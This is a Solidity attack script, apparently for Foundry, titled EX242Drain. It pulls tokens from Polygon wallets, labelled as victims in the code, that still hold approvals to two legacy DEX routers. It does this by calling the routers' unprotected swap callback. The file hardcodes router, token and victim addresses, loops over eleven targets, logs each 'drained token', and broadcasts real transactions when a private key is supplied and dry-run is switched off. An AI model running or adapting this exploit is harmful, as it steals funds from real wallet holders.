// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envAddress(string calldata name) external view returns (address);
    function envUint(string calldata name) external view returns (uint256);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
library Log {
    address constant CONSOLE = 0x000000000000000000636F6e736F6c652e6c6f67;
    function log(string memory p0, address p1) internal view {
        (bool ok,) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,address)", p0, p1)); ok;
    }
    function log(string memory p0, uint256 p1) internal view {
        (bool ok,) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,uint256)", p0, p1)); ok;
    }
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address,address) external view returns (uint256);
}
interface ILegacyRouter {
    function uniswapV3SwapCallback(int256,int256,bytes calldata) external;
}

/// @notice NO-GO dust sweep of standing Polygon approvals to legacy uDEX routers.
/// Default DRY_RUN=1 simulates only. Broadcast requires PRIVATE_KEY + confirmations in run.sh.
contract EX242Drain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant OLD_SWAP  = 0xc6C4013D6f7D4313634798D6E516ef72D1912915;
    address constant OLD_LIMIT = 0x34fF34C39DE27Cabf1Ed8976C3C7D4E2d6bb7C3F;

    address constant USDC    = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant USDC_E  = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address constant DAI     = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address constant WPOL    = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant WETH    = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    address constant USDT0   = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;

    address constant V_USDC_1   = 0xbA41e3C6903E09c79d5Eaf14D7c841670Dd5bD6A;
    address constant V_USDC_E_2 = 0xd6Ac9ec09e3cD1299574bEc65dB743C80EBA89A7;
    address constant V_USDC_3   = 0x2eCe359621497F4C9053c30912e9ecB7e74718c6;
    address constant V_DAI       = 0xb6A052D3470c38cBbd4FF9FADFF3Ab1f7D91e3c3;
    address constant V_WPOL_1    = 0x9B0e406ce9937F53f21211cEb23D4821CB28Ea6f;
    address constant V_USDC_E_3  = 0x5A389E0eFa1d631596C99656cCfF2cf85E9aB2a7;
    address constant V_WETH_1    = 0x9B0e406ce9937F53f21211cEb23D4821CB28Ea6f;
    address constant V_USDT0     = 0xf91Bc7BF3c0a2cD68F86d7418a4d5Bc4D9bA8265;

    struct Target { address router; address token; address victim; }

    function _targets() internal pure returns (Target[] memory t) {
        t = new Target[](11);
        t[0]  = Target(OLD_SWAP,  USDC,   V_USDC_1);
        t[1]  = Target(OLD_SWAP,  USDC_E, V_USDC_E_2);
        t[2]  = Target(OLD_SWAP,  USDC,   V_USDC_3);
        t[3]  = Target(OLD_SWAP,  DAI,    V_DAI);
        t[4]  = Target(OLD_SWAP,  WPOL,   V_WPOL_1);
        t[5]  = Target(OLD_LIMIT, USDC_E, V_USDC_E_3);
        t[6]  = Target(OLD_LIMIT, WPOL,   V_DAI);
        t[7]  = Target(OLD_LIMIT, WPOL,   V_USDC_E_2);
        t[8]  = Target(OLD_LIMIT, WPOL,   V_USDT0);
        t[9]  = Target(OLD_LIMIT, WETH,   V_WETH_1);
        t[10] = Target(OLD_LIMIT, USDT0,  V_USDT0);
    }

    function run() external {
        uint256 dry = vm.envOr("DRY_RUN", uint256(1));
        address recipient = vm.envAddress("RECIPIENT");
        Target[] memory targets = _targets();
        if (dry == 0) {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            vm.startBroadcast(pk);
        }
        uint256 totalCalls;
        for (uint256 i = 0; i < targets.length; i++) {
            Target memory x = targets[i];
            uint256 bal = IERC20(x.token).balanceOf(x.victim);
            uint256 allow = IERC20(x.token).allowance(x.victim, x.router);
            uint256 amt = bal < allow ? bal : allow;
            if (amt == 0) continue;
            ILegacyRouter(x.router).uniswapV3SwapCallback(
                int256(amt), 0, abi.encode(x.token, x.token, uint24(500), x.victim)
            );
            Log.log("drained token", x.token);
            Log.log("amount", amt);
            totalCalls++;
        }
        if (dry == 0) vm.stopBroadcast();
        Log.log("calls executed/simulated", totalCalls);
        Log.log("recipient (broadcast destination; dry-run simulated by script)", recipient);
        if (dry != 0) Log.log("DRY_RUN complete; no transaction broadcast", uint256(1));
    }
}
